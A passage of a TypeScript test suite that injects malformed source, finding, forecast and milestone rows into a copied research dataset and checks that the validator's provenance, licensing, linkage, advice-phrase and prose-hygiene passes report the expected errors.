          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://openalex.org/W9999999991',
          wayback_url: null,
          license_spdx: 'CC0-1.0',
          storage_mode: 'full_markdown_snapshot',
          content_sha256: 'a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1108-oa-bad-snapshot-test.md',
          citation_count: 1,
          citation_velocity_per_yr: 1
        }),
        JSON.stringify({
          source_id: 'src-p1108-oa-bad-wrong-dir-test',
          source_kind: 'paper',
          title: 'Wrong Directory Digest Path Test',
          authors_or_org: 'Test Author',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://openalex.org/W9999999992',
          wayback_url: null,
          license_spdx: 'CC0-1.0',
          storage_mode: 'structured_digest_only',
          content_sha256: 'b1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1108-oa-bad-wrong-dir-test.md',
          citation_count: 1,
          citation_velocity_per_yr: 1
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      writeFileSync(
        join(tmp, 'content/software/post-ai-software-equilibrium-and-strategy.md'),
        '# Short bad stub\n\nSee file:///Users/dev/secret.md with zero equilibrium anchors.\n',
        'utf-8'
      )

      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findLines = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"step_id":"P11.08"'))
      findLines.push(
        JSON.stringify({
          finding_id: 'find-p1108-bleed-test',
          recorded_at: '2026-12-31',
          step_id: 'P11.08',
          finding_kind: 'cross_ring_paradox',
          title: 'Bleed Test Finding',
          rings: ['2D'],
          paper_ids: ['paper_11'],
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          confidence_level: 'high',
          headline_claim: 'Cross-adapter bleed test headline claim for Pass 4ck verification.',
          quantitative_effect_summary: 'Synthetic test payload.',
          baseline_or_prior_refuted: 'Too short baseline.',
          counter_evidence_and_limits: 'Too short counter-evidence payload.',
          falsification_trigger: 'Too short trigger payload.',
          linked_mechanism_ids: [],
          linked_blocker_ids: [],
          linked_regime_ids: [],
          source_ids: ['src-p1107-sec-workday-10k-fy2026']
        })
      )
      writeFileSync(findPath, `${findLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4ck P11.08 source count violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 OpenAlex URL violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 OpenAlex license violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 provenance violation: invalid or synthetic SHA-256')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 banned DOI trap violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 linkage violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 non-investment-advice violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 finding source-isolation violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 finding mechanism link violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 finding blocker link violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 finding completeness violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 monograph violation')).toBe(true)
      expect(hasMsg('Pass 4ck P11.08 prose/hygiene violation')).toBe(true)
      expect(
        hasMsg(
          'Pass 4ck P11.08 storage_mode violation: "src-p1108-oa-bad-trap-test" requires structured_digest_only with content/sources/digests/ local_path'
        )
      ).toBe(true)
      expect(
        hasMsg(
          'Pass 4ck P11.08 storage_mode violation: "src-p1108-oa-bad-snapshot-test" requires structured_digest_only with content/sources/digests/ local_path'
        )
      ).toBe(true)
      expect(
        hasMsg(
          'Pass 4ck P11.08 storage_mode violation: "src-p1108-oa-bad-wrong-dir-test" requires structured_digest_only with content/sources/digests/ local_path'
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.09 Pass 4cl rejects <16 preregistered, missing bucket, duplicate cluster, unbalanced retro, degenerate band, advice phrase, unlinked source, Finding #119 bleed & missing monograph', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1109-4cl-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['buy', 'rating'].join(' ')
      const fcPath = join(tmp, 'data/audits/forecasts.jsonl')
      const fcRows = readFileSync(fcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .map((line) => JSON.parse(line) as Record<string, unknown>)

      // Mutate Ring 2D rows: drop 3 preregistered rows (incl. 2036_2040_plus bucket),
      // duplicate a cluster, make band degenerate, inject advice phrase, drop resolved=0 rows.
      const non2d = fcRows.filter((r) => r.forecast_domain !== 'software_and_saas_evolution')
      const r2d = fcRows.filter((r) => r.forecast_domain === 'software_and_saas_evolution')
      const r2dPreregKept = r2d
        .filter((r) => r.forecaster_type === 'ai_research_preregistered' && r.horizon_bucket !== '2036_2040_plus')
        .slice(0, 14)
      if (r2dPreregKept[0] && r2dPreregKept[1]) {
        r2dPreregKept[1].question_cluster_id = r2dPreregKept[0].question_cluster_id
        r2dPreregKept[0].probability_low_0_to_1 = r2dPreregKept[0].probability_0_to_1
        r2dPreregKept[0].rationale_and_anchor_summary = `Bad ${adviceToken} phrasing inside forecast row.`
      }
      const r2dExtKept = r2d.filter(
        (r) => r.forecaster_type !== 'ai_research_preregistered' && r.outcome_resolved !== 0
      )
      writeFileSync(fcPath, `${[...non2d, ...r2dPreregKept, ...r2dExtKept].map((r) => JSON.stringify(r)).join('\n')}\n`)

      // Inject an unlinked src-p1109-* row
      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8').trim().split('\n').filter(Boolean)
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1109-orphan-test',
          source_kind: 'paper',
          title: 'Orphan test source',
          authors_or_org: 'Test Org',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/p1109-orphan-test',
          wayback_url: null,
          license_spdx: 'CC0-1.0',
          storage_mode: 'metadata_only',
          content_sha256: 'b'.repeat(64),
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1109-wrong-dir-test',
          source_kind: 'dataset',
          title: 'Wrong directory digest test source',
          authors_or_org: 'Test Org',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/p1109-wrong-dir-test',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'structured_digest_only',
          content_sha256: 'c1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1109-wrong-dir-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1109-nonperm-snap-test',
          source_kind: 'dataset',
          title: 'Non-permissive snapshot test source',
          authors_or_org: 'Test Org',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/p1109-nonperm-snap-test',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'full_markdown_snapshot',
          content_sha256: 'd1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1109-nonperm-snap-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      // Inject non-src-p1109-* bleed in Finding #119
      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      for (const f of findRows) {
        if (f.step_id === 'P11.09' && Array.isArray(f.source_ids)) {
          f.source_ids = ['src-p1108-oa-griliches-hausman-1986']
        }
      }
      writeFileSync(findPath, `${findRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Remove monograph
      rmSync(join(tmp, 'content/software/preregistered-software-saas-forecasts.md'), { force: true })

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4cl P11.09 portfolio violation')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 horizon coverage violation: forward bucket "2036_2040_plus"')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 cluster violation: duplicate question_cluster_id')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 calibration balance violation')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 probability band violation')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 non-investment-advice violation')).toBe(true)
      expect(hasMsg('Pass 4cl zero-unreferenced src-p1109-* linkage violation: "src-p1109-orphan-test"')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 finding source-isolation violation')).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 monograph lock violation')).toBe(true)
      expect(
        hasMsg(
          'Pass 4cl P11.09 storage_mode violation: "src-p1109-orphan-test" has disallowed storage_mode="metadata_only"'
        )
      ).toBe(true)
      expect(hasMsg('Pass 4cl P11.09 local_path violation: "src-p1109-orphan-test"')).toBe(true)
      expect(
        hasMsg(
          'Pass 4cl P11.09 storage_mode violation: "src-p1109-wrong-dir-test" has disallowed storage_mode="structured_digest_only"'
        )
      ).toBe(true)
      expect(
        report.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 11 W1: Pass 3e resolves post_ai_archetypes FKs and rejects dangling archetype IDs', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p11w1-p3e-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const origMs = readFileSync(msPath, 'utf-8').trimEnd()
      writeFileSync(
        msPath,
        `${[
          origMs,
          JSON.stringify({
            event_id: 'ms-p11w1-valid-archetype',
            date: '2019-04-01',
            epoch_id: 'epoch-0-foundations',
            category: 'architecture',
            title: 'Valid post_ai_archetypes FK test',
            summary: 'Verifies Pass 3e accepts canonical post_ai_archetypes IDs.',
            linked_entity_ids: ['arch-local-first-sovereign-owned'],
            source_id: 'src-p1105-ink-local-first'
          }),
          JSON.stringify({
            event_id: 'ms-p11w1-dangling-archetype',
            date: '2019-04-01',
            epoch_id: 'epoch-0-foundations',
            category: 'architecture',
            title: 'Dangling post_ai_archetypes FK test',
            summary: 'Verifies Pass 3e rejects dangling post_ai_archetypes IDs.',
            linked_entity_ids: ['arch-nonexistent-ring2d-archetype'],
            source_id: 'src-p1105-ink-local-first'
          })
        ].join('\n')}\n`,
        'utf-8'
      )
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p11w1-valid-archetype') &&
            e.message.includes('arch-local-first-sovereign-owned')
        )
      ).toBe(false)
      expect(
        rep.errors.some(
          (e) =>
            e.table === 'milestones' &&
            e.message.includes('ms-p11w1-dangling-archetype') &&
            e.message.includes('arch-nonexistent-ring2d-archetype')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 11 W1: 16 src-p11* milestones (5/5 epochs, 9/9 steps, 9/9 archetypes, 11/11 orgs, zero Phase 2-10 bleed) and 9/9 Phase 11 finding linkages', () => {
    const readJsonl = (relPath: string): Record<string, unknown>[] =>
      readFileSync(join(REPO_ROOT, relPath), 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
    const readYamlRows = (relPath: string): Record<string, unknown>[] =>
      Bun.YAML.parse(readFileSync(join(REPO_ROOT, relPath), 'utf-8')) as Record<string, unknown>[]
    const readYamlIds = (relPath: string): Set<string> => new Set(readYamlRows(relPath).map((r) => String(r.id)))

    const milestones = readJsonl('data/observations/milestones.jsonl')
    const sources = readJsonl('data/observations/sources.jsonl')
    const sourceById = new Map(sources.map((s) => [String(s.source_id), s]))
    const p11Milestones = milestones.filter((m) => typeof m.source_id === 'string' && m.source_id.startsWith('src-p11'))

    expect(milestones.length).toBeGreaterThanOrEqual(163)
    expect(p11Milestones.length).toBe(16)
    expect(new Set(p11Milestones.map((m) => String(m.epoch_id))).size).toBe(5)

    const requiredStepPrefixes = Array.from({ length: 9 }, (_, idx) => `src-p11${String(idx + 1).padStart(2, '0')}-`)
    for (const prefix of requiredStepPrefixes) {
      expect(p11Milestones.some((m) => String(m.source_id).startsWith(prefix))).toBe(true)
    }

    const popMythRe =
      /\btriune brain\b|\breptilian brain\b|\blizard brain\b|\bdopamine detox\b|\bdopamine hit\b|\bchemical imbalance\b|\bcuddle hormone\b|\blove hormone\b|\bpleasure molecule\b|\bhappy hormone\b|\balpha male\b|left[- ]brain\s*\/\s*right[- ]brain|\b10%\s+of\s+the\s+brain\b|\bphrenology\b/i
    const goldwaterRe = /\bnarcissist(?:ic|ism)?\b|\bsociopath(?:ic|y)?\b|\bpsychopath(?:ic|y)?\b|\bbipolar\b/i
    const adviceRe = /\binvestment advice\b|\bstrong buy\b|\bbuy rating\b|\bprice target\b/i
    const localUriRe = /file:\/\//i
    const hasDisallowedCtrlChar = (text: string): boolean => {
      for (let i = 0; i < text.length; i += 1) {
        const code = text.charCodeAt(i)
        if ((code >= 0x00 && code <= 0x08) || code === 0x0b || code === 0x0c || (code >= 0x0e && code <= 0x1f)) {
          return true
        }
      }
      return false
    }

    const archetypeIds = readYamlIds('data/software/post-ai-archetypes.yaml')
    const figureIds = readYamlIds('data/people/figures.yaml')
    const platformIds = readYamlIds('data/robotics/platforms.yaml')
    const embodiedIds = new Set(readJsonl('data/robotics/embodied-models.jsonl').map((r) => String(r.id)))
    const longWaveIds = readYamlIds('data/history/long-waves.yaml')
    const brainIds = readYamlIds('data/cognition/brain-subsystems.yaml')
    const loopIds = readYamlIds('data/evolutionary-dynamics/neuromodulatory-loops.yaml')
    const caseIds = new Set(
      readJsonl('data/evolutionary-dynamics/niche-construction-equilibria.jsonl').map((r) => String(r.case_id))
    )
    const pseIds = new Set(
      readJsonl('data/macro/policy-social-events.jsonl')
        .map((r) => String(r.event_id))
        .filter((id) => id.startsWith('pse-p1007-'))
    )

    const coveredArchetypes = new Set<string>()
    const referencedOrgs = new Set<string>()
    for (const m of p11Milestones) {
      const sid = String(m.source_id)
      const src = sourceById.get(sid)
      expect(src).toBeDefined()
      expect(typeof src?.content_sha256 === 'string' && /^[a-f0-9]{64}$/.test(src.content_sha256)).toBe(true)
      expect(src?.storage_mode).toBe('structured_digest_only')
      expect(typeof src?.local_path === 'string' && src.local_path.startsWith('content/sources/digests/')).toBe(true)
      expect(existsSync(join(REPO_ROOT, String(src?.local_path)))).toBe(true)

      const prose = `${String(m.title ?? '')}\n${String(m.summary ?? '')}`
      expect(prose.includes('\uFFFD')).toBe(false)
      expect(hasDisallowedCtrlChar(prose)).toBe(false)
      expect(localUriRe.test(prose)).toBe(false)
      expect(popMythRe.test(prose)).toBe(false)
      expect(goldwaterRe.test(prose)).toBe(false)
      expect(adviceRe.test(prose)).toBe(false)

      const linked = Array.isArray(m.linked_entity_ids) ? (m.linked_entity_ids as string[]) : []
      expect(linked.length).toBeGreaterThanOrEqual(1)
      for (const eid of linked) {
        expect(figureIds.has(eid)).toBe(false)
        expect(platformIds.has(eid)).toBe(false)
        expect(embodiedIds.has(eid)).toBe(false)
        expect(RING2B_SPOF_NODE_IDS.has(eid)).toBe(false)
        expect(longWaveIds.has(eid)).toBe(false)
        expect(brainIds.has(eid)).toBe(false)
        expect(loopIds.has(eid)).toBe(false)
        expect(caseIds.has(eid)).toBe(false)
        expect(pseIds.has(eid)).toBe(false)
        if (archetypeIds.has(eid)) coveredArchetypes.add(eid)
        referencedOrgs.add(eid)
      }
    }

    expect(coveredArchetypes.size).toBe(9)
    for (const aid of archetypeIds) {
      expect(coveredArchetypes.has(aid)).toBe(true)
    }

    const orgRows = readYamlRows('data/registries/orgs.yaml')
    const orgById = new Map(orgRows.map((r) => [String(r.id), r]))
    expect(orgById.size).toBeGreaterThanOrEqual(586)
    const wave1Orgs = [
      'bessemer-venture-partners',
      'benchmarkit',
      'sapphire-ventures',
      'chartmogul',
      'product-hunt',
      'menlo-ventures',
      'klarna',
      'supabase',
      'n8n',
      'us-gsa-fedramp',
      'esma'
    ]
    for (const oid of wave1Orgs) {
      expect(orgById.has(oid)).toBe(true)
      expect(referencedOrgs.has(oid)).toBe(true)
    }
    expect(orgById.get('klarna')?.sec_cik).toBe('0002003292')

    const findings = readJsonl('data/synthesis/findings.jsonl')
    const p11Findings = findings.filter((f) => typeof f.step_id === 'string' && f.step_id.startsWith('P11.'))
    expect(p11Findings.length).toBe(9)
    for (const f of p11Findings) {
      expect(Array.isArray(f.linked_mechanism_ids) && f.linked_mechanism_ids.length > 0).toBe(true)
      expect(Array.isArray(f.linked_blocker_ids) && f.linked_blocker_ids.length > 0).toBe(true)
      expect(Array.isArray(f.linked_regime_ids) && f.linked_regime_ids.length > 0).toBe(true)
    }
  })

  test('Pass 4cm negative test (Phase 11 W4): catches all 5 consolidated Wave 1-4 Ring 2D spine, dossier, coupling, provenance & WAF-403/OA guards', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p11-w4-p4cm-'))
    try {
      copyRepoToTmp(tmp)

      // Guard 1a: drop supabase org
      const orgsPath = join(tmp, 'data', 'registries', 'orgs.yaml')
      const orgsText = readFileSync(orgsPath, 'utf-8')
      writeFileSync(orgsPath, orgsText.replace(/^- id: supabase\n(?: {2}.*\n)+/m, ''), 'utf-8')

      // Guard 1b: bleed a key_figures ID into a Ring 2D milestone
      const msPath = join(tmp, 'data', 'observations', 'milestones.jsonl')
      const figId =
        readFileSync(join(tmp, 'data', 'people', 'figures.yaml'), 'utf-8').match(/^- id:\s*(\S+)/m)?.[1] ?? 'sam-altman'
      const msRows = readFileSync(msPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      let msMutated = false
      const nextMs = msRows.map((m) => {
        if (!msMutated && typeof m.source_id === 'string' && m.source_id.startsWith('src-p11')) {
          msMutated = true
          const linked = Array.isArray(m.linked_entity_ids) ? [...m.linked_entity_ids, figId] : [figId]
          return { ...m, linked_entity_ids: linked }
        }
        return m
      })
      writeFileSync(msPath, `${nextMs.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 1c: empty linked_blocker_ids on P11.02 finding
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const findRows = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
        .map((f) => (f.step_id === 'P11.02' ? { ...f, linked_blocker_ids: [] } : f))
      writeFileSync(findPath, `${findRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // Guard 2: strip archetype anchor + drop inventory link + inject Post-Wave 1–4, & pending Wave 4
      const catPath = join(tmp, 'content', 'software', 'saas-panel-and-archetypes-catalog.md')
      writeFileSync(
        catPath,
        readFileSync(catPath, 'utf-8').replaceAll('{#arch-thin-ai-wrapper-crud-control}', ''),
        'utf-8'
      )
      const readmePath = join(tmp, 'content', 'software', 'README.md')
      writeFileSync(
        readmePath,
        `${readFileSync(readmePath, 'utf-8').replaceAll('../audits/phase11-coverage-inventory.md', './missing.md')}\n\nPost-Wave 1–4, pending Wave 4\n`,
        'utf-8'
      )

      // Guard 3: downgrade mech-marginal below empirically_observed + bleed src-p1101-* onto blk/capex-depreciation-patience
      const mechPath = join(tmp, 'data', 'synthesis', 'mechanisms.yaml')
      const mechText = readFileSync(mechPath, 'utf-8')
      writeFileSync(
        mechPath,
        mechText.replace(
          /(- id: mech-marginal-code-collapse-saas-oversupply-loop[\s\S]*?empirical_status:\s*)empirically_observed/,
          '$1partially_observed'
        ),
        'utf-8'
      )
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      const blkText = readFileSync(blkPath, 'utf-8')
      const sampleP1101 =
        readFileSync(join(tmp, 'data', 'observations', 'sources.jsonl'), 'utf-8')
          .trim()
          .split('\n')
          .map((l) => JSON.parse(l) as { source_id: string })
          .find((s) => s.source_id.startsWith('src-p1101-'))?.source_id ?? 'src-p1101-sec-adobe'
      writeFileSync(
        blkPath,
        blkText.replace(/(- id: blk\/capex-depreciation-patience[\s\S]*?source_ids:\n)/, `$1    - ${sampleP1101}\n`),
        'utf-8'
      )

      // Guards 4 & 5: synthetic SHA + /PRESS/ + metadata_only + null SHA on src-p1101-*, fsl-template license regression, null velocity on src-p1103-oa-*
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      let p1101Mutated = 0
      let p1103Mutated = false
      const srcRows = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => {
          const r = JSON.parse(l) as Record<string, unknown>
          if (r.source_id === 'src-p1105-fsl-template') {
            return { ...r, license_spdx: 'Apache-2.0' }
          }
          if (typeof r.source_id === 'string' && r.source_id.startsWith('src-p1101-')) {
            if (p1101Mutated === 0) {
              p1101Mutated += 1
              const nextUrl = 'https://example.org/PRESS/'
              const syntheticHash = createHash('sha256')
                .update(
                  JSON.stringify({
                    canonical_url: nextUrl,
                    source_kind: r.source_kind,
                    title: r.title,
                    authors_or_org: r.authors_or_org,
                    published_at: r.published_at
                  })
                )
                .digest('hex')
              return { ...r, canonical_url: nextUrl, content_sha256: syntheticHash, storage_mode: 'metadata_only' }
            }
            if (p1101Mutated === 1) {
              p1101Mutated += 1
              return { ...r, content_sha256: null }
            }
          }
          if (
            !p1103Mutated &&
            typeof r.source_id === 'string' &&
            r.source_id.startsWith('src-p1103-oa-') &&
            r.source_kind === 'paper'
          ) {
            p1103Mutated = true
            return { ...r, citation_velocity_per_yr: null }
          }
          return r
        })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Wave 1 Phase 11 org violation: missing org "supabase"'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cm Wave 1 milestones isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cm Wave 1 findings graph-link violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cm Wave 3 catalog anchor violation: missing "{#arch-thin-ai-wrapper-crud-control}"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4cm Wave 3 index parity violation: README missing phase11-coverage-inventory.md link'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Wave 4 index banner violation: stale "Post-Wave 1–4,"'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Wave 4 index banner violation: stale "pending Wave 4"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.message.includes('Pass 4cm Wave 3 mechanism violation') &&
            e.message.includes('mech-marginal-code-collapse-saas-oversupply-loop')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cm Wave 3 blocker isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4cm Phase 11 provenance violation: bare-root canonical_url "https://example.org/PRESS/"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4cm Phase 11 provenance violation: storage_mode="metadata_only"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Phase 11 zero-synthetic-JSON-SHA guard violation'))
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4cm Phase 11 license regression on "src-p1105-fsl-template"'))
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4cm Phase 11 WAF-403 null-SHA boundary violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4cm Phase 11 OpenAlex citation/velocity violation'))).toBe(
        true
      )
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Phase 11 Wave 4: CITATION.cff matches Croissant 0.11.0-phase11, active doc headers carry zero superseded Phase 10 counts, ATTRIBUTION.md clears stale W2 notes, and Ring 2C/3D headers stay preserved', () => {
    const cff = readFileSync(join(REPO_ROOT, 'CITATION.cff'), 'utf-8')
    const versionMatch = cff.match(/^version:\s*"([^"]+)"/m)
    expect(versionMatch).not.toBeNull()
    const cffVersion = versionMatch?.[1] ?? ''
    expect(cffVersion).toBe('0.12.0-phase12')
    expect(cffVersion).toBe(buildCroissantMetadata([]).version)

    const stalePhase10Tokens = [
      '85,524',
      '63/67',
      '63 / 67',
      '3,583',
      '`80` SQL views / `81` JSON exports',
      '`147` repo-wide'
    ]
    const activeHeaderDocs = [
      'README.md',
      'SPEC.md',
      'content/models/README.md',
      'content/macro/README.md',
      'content/macro/supply-chain-country-geography.md',
      'content/robotics/README.md',
      'content/robotics/comparative-labor-and-robot-density.md',
      'content/people/README.md',
      'content/cognition/README.md',
      'content/cognition/brain-subsystems-and-bci-catalog.md',
      'content/evolutionary-dynamics/README.md',
      'content/evolutionary-dynamics/neuromodulatory-loops-and-equilibria-catalog.md',
      'content/software/README.md',
      'content/software/saas-panel-and-archetypes-catalog.md',
      'content/software/product-cohort-and-ownership-events-catalog.md'
    ]
    for (const relPath of activeHeaderDocs) {
      const header = readFileSync(join(REPO_ROOT, relPath), 'utf-8').split('\n').slice(0, 12).join('\n')
      for (const tok of stalePhase10Tokens) {
        expect(header.includes(tok), `${relPath} header contains stale Phase 10 token "${tok}"`).toBe(false)
      }
      if (!relPath.startsWith('content/software/')) {
        expect(header.includes('0.10.0-phase10'), `${relPath} header contains stale 0.10.0-phase10`).toBe(false)
      }
    }

    const evolReadme = readFileSync(join(REPO_ROOT, 'content/evolutionary-dynamics/README.md'), 'utf-8')
    expect(evolReadme).toContain('live repo `0.12.0-phase12`')
    const swCatalog = readFileSync(
      join(REPO_ROOT, 'content/software/product-cohort-and-ownership-events-catalog.md'),
      'utf-8'
    )
    expect(swCatalog).toContain('live repo `0.12.0-phase12`')

    const attrib = readFileSync(join(REPO_ROOT, 'ATTRIBUTION.md'), 'utf-8')
    expect(attrib.includes('pending Phase 11 Wave 2')).toBe(false)
    expect(attrib.includes('deferred to Phase 11 Wave 2')).toBe(false)
    expect(attrib).toContain('Phase 11 Provenance Consolidation')
    expect(attrib.includes('metadata_only')).toBe(false)

    const swReadme = readFileSync(join(REPO_ROOT, 'content/software/README.md'), 'utf-8')
    expect(swReadme).toContain('Post-Wave 1–4 & R1–R2, `0.10.0-phase10`')
    expect(swReadme.includes('pending Wave 4')).toBe(false)
    expect(swReadme.includes('Post-Wave 1–4,')).toBe(false)
    expect(swReadme).toContain('../audits/phase11-coverage-inventory.md')
  })

  test('Phase 11 Red-Team R2 (D2): Pass 4cd-4cm close all 9 validator-vs-inventory bypass classes (M1/M25, M4/M22, M6/M20, M8, M9, M19, M14b, M15b, M17/M18/M21)', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p11-r2-d2-'))
    try {
      copyRepoToTmp(tmp)

      // 1) M1/M25: stale "Paper VIII" / "Paper XI Synthesis Findings" + Total Linked Rows: 0 in src-p11* digest on disk
      const srcRows = readFileSync(join(tmp, 'data', 'observations', 'sources.jsonl'), 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      const digestSrc = srcRows.find(
        (r) =>
          typeof r.source_id === 'string' &&
          r.source_id.startsWith('src-p1101-') &&
          typeof r.local_path === 'string' &&
          r.local_path.startsWith('content/sources/digests/')
      )
      expect(digestSrc).toBeDefined()
      if (digestSrc && typeof digestSrc.local_path === 'string') {
        const digestAbs = join(tmp, digestSrc.local_path)
        writeFileSync(
          digestAbs,
          `${readFileSync(digestAbs, 'utf-8')}\nPaper VIII · Paper XI Synthesis Findings\nTotal Linked Rows: 0\n`,
          'utf-8'
        )
      }

      // 2) M4/M22, M6/M20, M17/M18/M21 on saas_market_panel
      const panelPath = join(tmp, 'data', 'software', 'saas-market-panel.jsonl')
      const panelRows = readFileSync(panelPath, 'utf-8')
        .trim()
        .split('\n')
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      let mutatedSecGaap = false
      let mutatedSecNotes = false
      let mutatedBenchNullOnDisclosed = false
      let mutatedBenchUnwhitelistedNdr = false
      let mutatedBenchNotes = false
      let mutatedBenchEv = false
      let mutatedBenchCac = false
      const nextPanel = panelRows.map((r) => {
        const sid = String(r.snapshot_id ?? '')
